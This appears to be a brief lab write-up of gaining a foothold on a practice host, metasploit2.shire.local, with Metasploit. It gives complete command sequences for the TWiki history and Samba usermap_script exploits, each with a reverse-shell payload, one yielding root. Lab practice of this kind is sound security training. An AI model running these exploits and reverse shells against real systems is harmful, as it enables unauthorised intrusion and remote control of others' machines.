# Intro 

I used metasploit to target metasploit2.shire.local and picked two different methods to get into it and obtain a foothold.

## Tips


```
options
```
This will allow you to see your options

```
show
```
Show can be combined with most variables to see what options you have.

```
sessions -i (number)
```
This allows you to go into a session based on the number. sessions can be used with show to see what you have available.
## Port 80 apache foothold


this was fast and only needed to use the one exploit
```
use exploit/unix/webapp/twiki_history
set payload cmd/unix/reverse
set RHOST 10.0.5.33
set LHOST wg0
set LPORT 443
exploit
session -i 1
```


## Port 443 samba 

For samba I did a scanner and then and exploit the first set of commands is for scanning samba and the second chunk provided root
```
use auxiliary/scanner/smb/smb_version
set RHOST 10.0.5.33
exploit
```

```
use exploit/multi/samba/usermap_script
set payload cmd/unix/reverse
set RPORT 445
set RHOST 10.0.5.33
set LHOST wg0
set LPORT 443
exploit
```

